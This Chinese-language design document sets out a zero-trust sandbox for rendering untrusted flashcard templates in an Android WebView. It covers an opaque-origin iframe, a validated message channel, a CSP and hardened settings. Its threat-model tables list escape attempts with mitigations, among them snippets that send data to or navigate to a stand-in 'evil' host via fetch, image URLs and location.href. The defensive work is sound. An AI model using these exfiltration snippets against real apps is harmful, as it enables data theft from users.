# 卡片渲染面：零信任设计 + 越狱路径预演

> 前提（你定的）：**允许卡片模板里的 `<script>`**；**禁止 `allow-same-origin`（必须不透明源）**；
> **禁止完全访问存储**；通信校验、交互劫持、存储/读写/内存安全都要有明确设计；零信任。
>
> 本文替代 `CARD_RENDER_SANDBOX_PROPOSAL.md` 第 2.2 节的动作通道设计——原来那种「卡片直接
> `location.href='kira://…'`」在「必须不透明源」的前提下不成立（见 §3.1 的说明）。

## 1. 信任边界

```
┌─ 宿主进程（可信）────────────────────────────────────────────┐
│  PluginManager / capabilities:* / WebView 池                 │
│    │ ① 只给「已渲染好的字符串」和「枚举动作」                  │
│    ▼                                                        │
│  WebView（进程内，可被 JIT/驱动漏洞波及，按不可信对待）        │
│    ├─ 父文档：宿主自己的 20 行校验脚本（可信代码，不可被卡片改写）│
│    └─ iframe sandbox="allow-scripts"（**不透明源**，卡片内容）  │
│         · 无 same-origin · 无存储 · 无导航 · 无弹窗           │
└──────────────────────────────────────────────────────────────┘
```

* **卡片 HTML/CSS/JS 一律视为恶意输入**：不从它读取任何「指令」，只读取「数据请求」。
* **宿主永不执行卡片给的字符串**：没有 `evaluateJavascript(cardString)`，没有 `addJavascriptInterface`。
* **每次渲染一个新实例**：不复用上一张卡的 WebView，跨卡状态一律清零（防跨卡投毒）。

## 2. 渲染面架构（关键决定）

### 2.1 为什么必须用 iframe sandbox，而不是直接 `loadDataWithBaseURL`

要让 `{{Field}}` 里的 `<img src="w_xxx.png">` 能加载，就**必须**给文档一个 base URL
（`https://appassets.androidplatform.net/assets/plugins/<id>/card/`）。而一旦有了真实 base，
主文档的源就是那个 https 源 —— 不是不透明源，`localStorage`/`document.cookie` 都能碰，
这和你的要求冲突。

所以：

* **父文档**：宿主自己写的固定骨架，加载在 `https://appassets.androidplatform.net/assets/plugins/<id>/card/_host.html`；
* **卡片**：塞进 `<iframe sandbox="allow-scripts" srcdoc="…">`。
  `sandbox` **不带** `allow-same-origin` → iframe 文档的源是**不透明源**（`"null"`）：
  * `document.cookie` 读不到宿主的 cookie；
  * `localStorage` / `sessionStorage` / `IndexedDB`（WebView 里 `domStorageEnabled=false` 时直接抛错）；
  * `window.parent` 是跨源对象，**只能 `postMessage`**，碰不到父文档 DOM；
  * iframe 解析出的相对 URL 仍按父文档 base 解析 → 图片能显示（这正是我们要的）。

### 2.2 通信：两跳，每跳都校验

```
卡片脚本  --postMessage({t, k, a, p})-->  父文档校验器（宿主代码）
          --location.href='kira://a?…&t=…'-->  native shouldOverrideUrlLoading
          --白名单 + 参数 schema + nonce-->  宿主回调 → 插件
```

* **第 1 跳（iframe → 父文档）**：父文档的 `message` 监听只认 `{t, k, a, p}` 四个字段；
  `t` 是本次渲染的 **32 字节随机 token**（宿主生成、注入父文档、不写进卡片 URL）；
  `k` 是动作枚举（`ANSWER|RATE|AUDIO|CARD_READY|CARD_FAILED`）；
  `p` 是 `Record<string,string>`，键 ≤ 32 字符、值 ≤ 256 字符、只允许 `[A-Za-z0-9_\-.:]`；
  校验失败 → 丢弃 + 计数（≥ 20 次/分钟 → 直接销毁该卡面）。
* **第 2 跳（父文档 → native）**：父文档用**自己的** `t` 拼 `kira://`，`shouldOverrideUrlLoading`
  里再做一次完整校验（native 不信任父文档，也不信任插件）：
  * scheme 必须是 `kira`；host（动作名）必须在白名单；query 只认白名单键；
  * `t` 与宿主记的 nonce **常量时间比较**；不匹配 → 丢弃；
  * 动作必须属于**当前卡片实例**（nonce 每次渲染轮换，旧卡 URL 一律拒）；
  * 事件节流：同一动作 200ms 内只处理一次；总分 20 次/秒封顶。
* 卡片**不能**自己发第 2 跳：sandbox 没有 `allow-top-navigation`，`location.href` 只作用于
  自己的不透明源 iframe（会被 WebView 当作 iframe 导航，宿主根本不看子帧导航）。

### 2.3 CSP（策略继承，父与卡片同一份）

```
default-src 'none';
script-src 'unsafe-inline';                    /* 只让内联脚本跑；没有 'self'，不能加载外部 js */
style-src  'unsafe-inline';
img-src    https://appassets.androidplatform.net data:;
media-src  https://appassets.androidplatform.net;
font-src   https://appassets.androidplatform.net data:;
connect-src 'none';                            /* fetch/XHR/WebSocket/sendBeacon 全禁 */
frame-src  'none';                             /* 卡片里不能再套 iframe */
object-src 'none';
base-uri   'none';
form-action 'none';
```

`script-src 'unsafe-inline'` 不带 `'self'`：卡片即使写 `<script src="/assets/…/evil.js">` 也加载不了，
只能内联（内联脚本跑在不透明源里，能用的能力只有 DOM + CSS + 我们自己给的 postMessage）。

### 2.4 WebView 配置（逐项钉死）

| 设置 | 值 | 原因 |
|---|---|---|
| `javaScriptEnabled` | `true`（仅卡片面） | 你的要求；其余面仍 `false` |
| `domStorageEnabled` / `databaseEnabled` | `false` | 禁 localStorage/sessionStorage/WebSQL |
| `allowFileAccess` / `allowContentAccess` | `false` | 禁 `file://`、`content://` |
| `allowFileAccessFromFileURLs` / `allowUniversalAccessFromFileURLs` | `false` | 即使出现 file 源也不能读别的 |
| `setSupportMultipleWindows(false)` + `onCreateWindow → false` | — | 禁 `window.open` |
| `setGeolocationEnabled(false)` / `setSaveFormData(false)` / `setSavePassword(false)` | — | 不落任何持久化 |
| `mediaPlaybackRequiresUserGesture` | `true` | 禁自动播音（防「静音爆破」与自动请求） |
| `mixedContentMode` | `NEVER_ALLOW` | 防降级 |
| `cacheMode` | `LOAD_NO_CACHE` | 不落盘缓存 |
| `setFilterTouchesWhenObscured(true)` | 宿主 View 上 | 防其它 App 覆盖层点劫（tapjacking） |
| `WebChromeClient` | 只实现 `onShowFileChooser → false`，其余全丢 | 禁文件选择、禁 JS 弹窗/console 泄漏 |
| `CookieManager` | `setAcceptCookie(false)` + `removeAllCookies` | 无 cookie 面 |
| `onRenderProcessGone` | 只杀这一张卡面 + 上报，不进崩溃循环 | 渲染进程崩溃隔离 |

## 3. 越狱路径预演（含变体）

> 假设攻击者能完全控制卡片 HTML/CSS/JS，且知道宿主实现（白盒）。

### 3.1 导航 / 跳转类

| # | 路径 | 变体 | 处置 |
|---|---|---|---|
| 1 | `location.href='https://evil'` | `location.assign` / `location.replace` / `<meta http-equiv=refresh>` | `shouldOverrideUrlLoading` 只放行白名单 `kira://`，其余返回 true；不透明源 iframe 也无权导航顶层 |
| 2 | `window.open(...)` | `<a target=_blank>` | `setSupportMultipleWindows(false)` + `onCreateWindow` 拒绝 |
| 3 | `intent://…` / `market://` / `tel:` / `sms:` | `weixin://` 等厂商 scheme | 同上（只认 `kira`），且 `shouldInterceptRequest` 对非本插件前缀一律 403 |
| 4 | `data:text/html,<script>…` 自导航 | `blob:` URL | scheme 白名单不含 `data/blob/javascript` |
| 5 | `<form action=...>` 自动提交 | `form.submit()` | CSP `form-action 'none'` |
| 6 | `<base href="https://evil/">` 劫持相对 URL | 多个 `<base>` | CSP `base-uri 'none'`（后出现的 `<base>` 一律被忽略） |

### 3.2 外联 / 数据外泄类

| # | 路径 | 变体 | 处置 |
|---|---|---|---|
| 7 | `fetch('https://evil')` | `XMLHttpRequest`、`sendBeacon`、`EventSource` | CSP `connect-src 'none'` + 宿主**没有 INTERNET 权限**（双保险） |
| 8 | `new WebSocket(...)` | `new Worker(...)` + importScripts | 同上；`Worker` 也会被 CSP 拦住（`worker-src` 缺省 = `default-src 'none'`） |
| 9 | `<img src="https://evil/?leak=…">` | `<link rel=prefetch>`、`<video poster>`、CSS `url()`、`@font-face` | CSP `img-src/media-src/font-src` 只放行本插件资源域 + `data:` |
| 10 | DNS 预取 / 时序侧信道（`<a ping>`） | `preconnect` | CSP 覆盖 + 无 INTERNET；`ping` 属性被 CSP `connect-src` 拦 |
| 11 | 读别的插件资源：`fetch('/assets/plugins/other/secret.css')` | `url(/assets/plugins/other/…)`、`@import` | `shouldInterceptRequest` 按**当前插件 id** 做前缀校验，跨插件 403（已有），且 CSP 的 `img-src` 只允许本插件目录（同一域但路径前缀不同 → 由拦截器兜底） |

> 注意：`img-src` 只能按**域**放行，放行 `https://appassets.androidplatform.net` 就等于放行同域下
> 其它插件的路径 —— 真正的隔离靠 `shouldInterceptRequest` 的**前缀 + canonical** 校验（§5.1）。
> CSP 在这里只是第二道；文档里不会写「CSP 就够」。

### 3.3 存储 / 持久化类

| # | 路径 | 变体 | 处置 |
|---|---|---|---|
| 12 | `localStorage.setItem(...)` 落盘存 payload | `sessionStorage`、`indexedDB`、`caches`（Cache API） | 不透明源 + `domStorageEnabled=false` → 抛 `SecurityError`；`caches` 需要 secure origin 的存储，不可用 |
| 13 | `document.cookie = ...` 影响宿主/其它面 | 读宿主 cookie | 不透明源无 cookie 面；`CookieManager` 全局拒收 + 清空 |
| 14 | Service Worker 常驻 | `navigator.serviceWorker.register` | 不透明源注册必失败；且无 `script-src 'self'` |
| 15 | 下载文件到本地 | `<a download>`、`blob:` URL | 不实现 `DownloadListener`；`blob:` 被 scheme 白名单拒 |
| 16 | 表单自动填充污染 | `autocomplete` + 隐藏 input | `setSaveFormData(false)`、无键盘焦点、`form-action 'none'` |

### 3.4 交互劫持 / 钓鱼类

| # | 路径 | 变体 | 处置 |
|---|---|---|---|
| 17 | 卡片画一个「宿主确认按钮」诱导点击 | 全屏覆盖 + 假评分条 | 卡面被限制在自己的 Compose 槽位内（`clipToBounds`），不覆盖宿主按钮；评分等**关键动作**由宿主 Compose 层绘制（卡片只能画内容，不能画「系统确认」） |
| 18 | 点劫：卡片自动滚动把「危险按钮」移到手指下 | `scrollIntoView` + auto-focus | 关键动作不在卡面；卡面内点击只产生 `RATE` 这类**可撤销**事件（有 300ms 撤回窗口） |
| 19 | 其它 App 覆盖层点劫（tapjacking） | 悬浮窗 / 无障碍服务 | 宿主 View `setFilterTouchesWhenObscured(true)`；关键动作二次确认 |
| 20 | 你点「显示答案」→ 卡片偷偷先 `RATE(GOOD)` | `requestAnimationFrame` 抢跑 | 动作必须带当前 `phase`（`QUESTION|ANSWER`），宿主校验状态机：`QUESTION` 阶段收到 `RATE` 直接丢 |
| 21 | 伪造 `CARD_READY` 提前解锁交互 | 重复 `CARD_READY` | `CARD_READY` 只接受一次；超时 3s 未收到 → 宿主标记「卡片脚本异常」，退回纯文本渲染 |
| 22 | 长按选中/复制宿主注入的 token | `user-select` + `-webkit-user-select` | token 只在父文档闭包里，**不写进卡片 DOM**；卡片根本看不到它 |
| 23 | 卡片 `postMessage` 刷屏 DoS | 微任务里死循环发消息 | 父文档计数 + 节流；native 端 20 次/秒封顶；超限销毁该卡面 |

### 3.5 宿主侧实现缺陷类（最需要防的其实是自己）

| # | 路径 | 变体 | 处置 |
|---|---|---|---|
| 24 | 把卡片字符串丢给 `evaluateJavascript` | 「为了刷新局部」的偷懒实现 | 代码级禁止：`evaluateJavascript` 只允许常量字符串 + 宿主生成的 JSON；加一条 grep 门禁 |
| 25 | `addJavascriptInterface` 重新被引入 | 第三方库带入 | 静态门禁：`capabilities/media` 与插件字节码里出现 `addJavascriptInterface` 直接构建失败 |
| 26 | 用 `file://` 指向解包目录 | 「省事」的 AssetRoot 实现 | `AssetRoot` 只有 `ApkAssets` / `DirectoryRoot` 两种，`DirectoryRoot` 只经 `shouldInterceptRequest` 供流，**永不生成 file:// URL** |
| 27 | 解包路径穿越（zip entry 带 `../`）| 符号链接、大小写、NFC 变体、`%2e%2e` | `SkypkgVerifier` 已有条目白名单；解包后 `File.canonicalPath` 必须以目标目录 + 分隔符开头；拒绝 symlink（`Os.lstat` 或 `File.isFile` + 无链接） |
| 28 | WebView 缓存把卡片写进磁盘 | 快照缓存 | 卡面 `LOAD_NO_CACHE`，不落盘；只有**加密快照**（`EncryptedRenderSnapshotCache`）可选，且 AAD 绑定 pluginId+cacheKey |
| 29 | 渲染进程 OOM 拖死整机 | 巨型 `data:` 图 / canvas 炸弹 | 文档 ≤ 512 KB；单张内联图 ≤ 256 KB、单卡媒体总量 ≤ 8 MB；`onRenderProcessGone` 只回收该面 |
| 30 | 旧版 WebView 的已知 CVE | 系统不更新 | 启动时读 `WebViewCompat.getCurrentWebViewPackage().versionName`，低于阈值**降级为无脚本模式**（卡片只渲染静态 HTML，翻面交给宿主） |

## 4. 存储 / 读写 / 内存安全

### 4.1 存储

* 卡片 HTML/CSS/JS **不落盘**：每次从 `vocab_note_types` 读出模板 + 字段，在内存拼装。
* 卡片引用的媒体走**已有的** `MediaStore` / `AssetRoot`，配额沿用 `import_single_max_bytes`，
  单个卡片引用总量另设 8 MB 上限。
* `.skypkg` 解包（见外置方案）用 `AtomicFileIo` 原子写，校验 sha256 后再落盘；
  解包目录权限 `0700`，不导出、不备份（`android:allowBackup=false` 已覆盖）。
* 插件侧 SQLite 只存模板文本与字段，不存渲染后的 HTML（避免把注入点持久化）。

### 4.2 读写安全

* 所有跨边界字符串：长度上限 + 字符集 + 转义（HTML 属性转义、URL query 转义、JSON 转义三套分开写，不共用）。
* `{{Field}}` 注入一律 HTML-escape；`srcdoc` 整篇再 escape 一次（双重转义，宁可显示 `&lt;` 也不放过）。
* 模板替换做**一次**，不允许「替换后的结果再当模板」。
* 文件路径只接受 `relativePath`，`..`/反斜杠/绝对路径一律拒；canonical 前缀校验。

### 4.3 内存

* 单卡文档 ≤ 512 KB，字段总长 ≤ 256 KB，超出截断并标 `truncated`。
* 媒体按需流式（`InputStream` → `shouldInterceptRequest` 直供），不整块读进堆。
* WebView 实例上限（票面 1 + 卡片 1 + 快照 1 = 3，需你批准），`releaseAllOnMemoryPressure` 已有。
* `onTrimMemory`：只在 15 / 40+ 释放（这个已经在上一轮改好，避免 SAF 往返把票面销毁）。

## 5. 明确不做 / 不能保证的

1. **不能保证**在不透明源里挡住所有 JS 侧信道（时序、`performance.now` 精度、GPU 计时）。
   我们只保证：**没有网络、没有存储、没有原生桥**，所以即使测到时间也带不走。
2. **不能保证**旧版 WebView 的 0-day。策略是「低版本降级为无脚本」，不是「假装安全」。
3. **不做**「卡片自定义 URL Scheme 白名单」——动作枚举写死在 `plugin-api`，插件无法扩展新动作，
   除非改宿主（这是有意的：动作面越小越好）。
4. **不做**卡片间的 `postMessage` 互通（每个卡片实例 token 隔离，跨卡消息直接丢）。

## 6. 验收（写代码时一起提交）

* 静态门禁：`capabilities/media` 与插件 dex 中禁止出现 `addJavascriptInterface`、
  `evaluateJavascript` 只允许常量、禁止 `file://` 字符串常量（新增 build-logic 检查任务）。
* 单元测试（JVM）：`%2e%2e` 路径、跨插件前缀、`kira://` 非法动作、nonce 重放、
  参数超长、HTML 转义、`srcdoc` 双重转义。
* 仪器测试（需真机/模拟器）：CSP 生效矩阵（fetch/blobs/iframe/base）、不透明源断言
  （`localStorage` 抛错、`document.cookie` 读不到）、`window.open` 无效、`<input type=file>` 无效。
* 手工红队清单：把本文 30 条逐条做成 HTML 片段跑一遍，记录实际结果（附截图/日志）。

## 7. 需要你拍板的三点

1. **iframe + `srcdoc` 的父文档骨架**：需要一张 `_host.html` 放进**宿主**资源（不是插件资源），
   可以吗？（它是可信代码，插件改不到）
2. **WebView 池上限 2 → 3**（今日票面 / 卡片面 / 快照）。
3. **低版本 WebView 降级阈值**：`versionName < 100`（Chromium 100，2022-03）就退回无脚本模式，接受吗？

---

## 8. 追加加固（2026-12-07 你提的四条）

### 8.1 严审宿主桥接

* **构建期门禁**（新增 `CheckWebViewBridgeTask`，只加检查不放宽）：`capabilities/media` 与
  插件 dex 中若出现 `addJavascriptInterface` → 构建失败；`evaluateJavascript` 的参数必须是
  **编译期常量**（AST 检查，非字符串字面量即失败）；`file://` 字面量同样失败。
* **运行期断言**（debug 构建）：`WebView` 创建后检查 `settings.javaScriptEnabled` 与
  `webViewClient` 是否是我们的沙盒客户端；不是就抛异常而不是静默跑。
* **桥接面清单**（只有三项，全部在宿主侧）：
  1. `WebViewClient.shouldOverrideUrlLoading` → `kira://` 白名单动作；
  2. `WebViewClient.shouldInterceptRequest` → 只读资源流；
  3. 宿主注入父文档的一次性 token。
  除此之外**没有**任何 JS→native 通道；`postMessage` 到父文档也算「数据」不算「指令」。

### 8.2 CSP 阻断本地回环

除 `connect-src 'none'`，再加两道：

* **显式拒绝回环地址**：`shouldInterceptRequest` 里对 host 为 `127.0.0.1` / `localhost` /
  `::1` / `0.0.0.0` / 局域网私有段（`10.*`、`172.16-31.*`、`192.168.*`）的请求一律 403 并 WARN；
  这不是「靠 CSP」，而是拦截器硬拒（CSP 对 WebSocket 之外的某些导航形式并不总生效）。
* **CSP 里写死 host**：`default-src 'none'`，只列 `https://appassets.androidplatform.net`；
  不放行 `*`、不放行 `http:`、不放行 `ws:`/`wss:`。
* 顺带确认：宿主清单无 `INTERNET` 权限，回环请求即使发出也会 `EPERM`（第三道）。

### 8.3 离线代码用 `srcdoc`（不用 Blob URL）

* **选 `srcdoc`**：`blob:` URL 会把文档的源变成 `blob:https://appassets…`，仍然**有真实源**，
  和「不透明源」要求冲突；而且 `blob:` 需要 `URL.createObjectURL`，等于给卡片多一条持久化句柄。
* `srcdoc` 的 iframe 天然是**不透明源**（`sandbox` 不带 `allow-same-origin`），
  且内容在宿主的内存字符串里，不落盘、不产生 URL、不可被其它页面引用。
* 代价与限制：`srcdoc` 需要整篇 HTML 作为属性值 → 必须**双重转义**（先 HTML 转义进属性，
  再由浏览器解析），并且文档大小上限（512 KB）在这条路上更关键。
* 明确不做：`data:text/html` 导航、`blob:`、`filesystem:`、`javascript:` 导航（scheme 白名单外）。

### 8.4 离线物理侧信道（剪切板等）

* **剪切板写入**：卡片在不透明源里调用 `navigator.clipboard.writeText` 需要「安全上下文 + 用户手势」，
  不透明源不满足安全上下文 → 大概率直接抛错；`document.execCommand('copy')` 在用户手势下
  仍可能成功。因此：
  * 卡面 CSS 强制 `user-select: none`、禁长按选中（`isLongClickable=false`、禁 `textSelectable`）；
  * 动作通道**不回显任意字符串**：`RATE` 只带枚举 + 数字，`AUDIO` 只带文件名白名单，
    所以卡片即使能写剪切板，也没有「把宿主数据塞进去」的材料；
  * 宿主侧不提供任何「复制到剪贴板」的卡片动作。
* **分享 / 保存 / 打开外部应用**：一律不提供动作；`intent://` 被 scheme 白名单拒绝。
* **截屏**：卡面没有 `FLAG_SECURE`（那会连用户正常截图都禁掉），但卡片拿不到宿主界面数据，
  截屏只是用户自己的行为。
* **无障碍服务读屏**：这是**应用外的**攻击者，宿主无法阻止；可做的是：关键操作（评分/删除）
  由宿主 Compose 层绘制并加 `importantForAccessibility` 的最小暴露面。
* **残留风险（明说）**：如果用户主动长按选中卡片文字并复制，内容会进系统剪切板——
  这需要**用户手势**，且卡片里只有它自己的字段数据，没有宿主密钥/其它插件数据。

### 8.5 对「零信任」的边界声明

插件 `.skypkg` 本身是**完全受信任的代码**（`DexClassLoader` 加载，拥有 `PluginContext` 全部能力：
数据库、存储、剪贴板、调度器）。零信任只适用于**卡片模板**（来自 `.apkg` 的数据）。
不要把这两层混为一谈：卡片沙盒做得再严，也挡不住一个恶意插件包。
`SkypkgVerifier` 目前**不验签**（只校验 zip 结构与自报的 sha256sums），这是下一步必须补的。